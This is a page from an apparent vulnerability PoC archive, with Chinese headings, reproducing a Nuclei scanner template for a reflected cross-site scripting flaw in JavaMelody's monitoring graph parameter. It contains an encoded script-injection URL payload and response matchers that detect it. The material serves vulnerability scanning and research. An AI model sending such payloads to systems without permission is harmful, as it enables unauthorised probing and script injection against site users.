---
title: 'java-melody-xss: JavaMelody - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: ''
product: JavaMelody
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/java-melody-xss.yaml
biupoc_url: https://poc.biu.life/ti/YiHx00xRnIZDNU5NuxWwyRCfKNHKv2QLzdz4Ry6zC44FVDCsegaeGOZo0_g-j48VEpSOwRVrCYAnhiblVpxMfjK9pYIh
references:
- https://nvd.nist.gov/vuln/detail/CVE-2018-12432
- https://github.com/javamelody/javamelody/issues/438
- https://security.snyk.io/vuln/SNYK-JAVA-NETBULLJAVAMELODY-472721
- https://www.sourceclear.com/vulnerability-database/security/cross-site-scripting-xss/java/sid-6801/
- https://github.com/advisories/GHSA-cqhr-jqvc-qw9p
- https://s4e.io/tools/javamelody-cross-site-scripting
- https://advisories.gitlab.com/maven/net.bull.javamelody/javamelody-core/CVE-2013-4378/
- https://www.cybersecurity-help.cz/vdb/SB2018062006
- https://github.com/Hurdano/JavaMelody-XSS
- https://security.snyk.io/vuln/SNYK-JAVA-NETBULLJAVAMELODY-30452
- https://github.com/javamelody/javamelody/issues/252
---

# java-melody-xss: JavaMelody - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/YiHx00xRnIZDNU5NuxWwyRCfKNHKv2QLzdz4Ry6zC44FVDCsegaeGOZo0_g-j48VEpSOwRVrCYAnhiblVpxMfjK9pYIh) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：JavaMelody
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

JavaMelody contains a cross-site scripting vulnerability via the monitoring parameter. An attacker can execute arbitrary script in the context of the affected site. This can allow the attacker to steal cookie-based authentication credentials and launch other attacks.

## PoC

```yaml
id: java-melody-xss

info:
  name: JavaMelody - Cross-Site Scripting
  author: kailashbohara
  severity: high
  description: JavaMelody contains a cross-site scripting vulnerability via the monitoring parameter. An attacker can execute arbitrary script in the context of the affected site. This can allow the attacker to steal cookie-based authentication credentials and launch other attacks.
  reference:
    - https://github.com/Hurdano/JavaMelody-XSS
    - https://github.com/javamelody/javamelody/pull/555
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-80
  metadata:
    max-request: 1
  tags: xss,javamelody,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/monitoring?part=graph&graph=usedMemory%3C%2Fscript%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E'

    matchers-condition: and
    matchers:
      - type: word
        words:
          - '</script><script>alert(document.domain)</script>'

      - type: word
        part: header
        words:
          - text/html

      - type: status
        status:
          - 200
# digest: 4b0a004830460221008d42436bc13f74aac6822a33df71deccd8355e01ac66bcb265cc0c4d8d282bf2022100a9f37cefb84eacb5bef8a0f2c8a3cd26cc69d9da6a65be496402e26d5e91e826:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_java-melody-xss-javamelody-cross-site-scripting.yaml`](../../pocs/2025/2025_java-melody-xss-javamelody-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/java-melody-xss.yaml
- https://nvd.nist.gov/vuln/detail/CVE-2018-12432
- https://github.com/javamelody/javamelody/issues/438
- https://security.snyk.io/vuln/SNYK-JAVA-NETBULLJAVAMELODY-472721
- https://www.sourceclear.com/vulnerability-database/security/cross-site-scripting-xss/java/sid-6801/
- https://github.com/advisories/GHSA-cqhr-jqvc-qw9p
- https://s4e.io/tools/javamelody-cross-site-scripting
- https://advisories.gitlab.com/maven/net.bull.javamelody/javamelody-core/CVE-2013-4378/
- https://www.cybersecurity-help.cz/vdb/SB2018062006
- https://github.com/Hurdano/JavaMelody-XSS
- https://security.snyk.io/vuln/SNYK-JAVA-NETBULLJAVAMELODY-30452
- https://github.com/javamelody/javamelody/issues/252
